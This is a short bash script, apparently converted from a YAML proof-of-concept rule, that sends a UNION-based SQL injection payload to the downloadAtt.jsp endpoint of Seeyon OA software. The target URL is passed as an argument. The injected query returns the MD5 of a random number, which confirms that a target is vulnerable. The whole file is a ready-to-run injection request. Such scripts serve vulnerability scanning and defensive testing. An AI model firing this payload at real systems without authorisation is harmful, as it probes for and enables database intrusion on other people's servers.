#!/bin/bash
# Converted from pocs\seeyon-wooyun-2015-0108235-sqli.yml

rand=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/yyoa/ext/trafaxserver/downloadAtt.jsp?attach_ids=(1)%20and%201=2%20union%20select%201,2,3,4,5,md5($rand),7--"
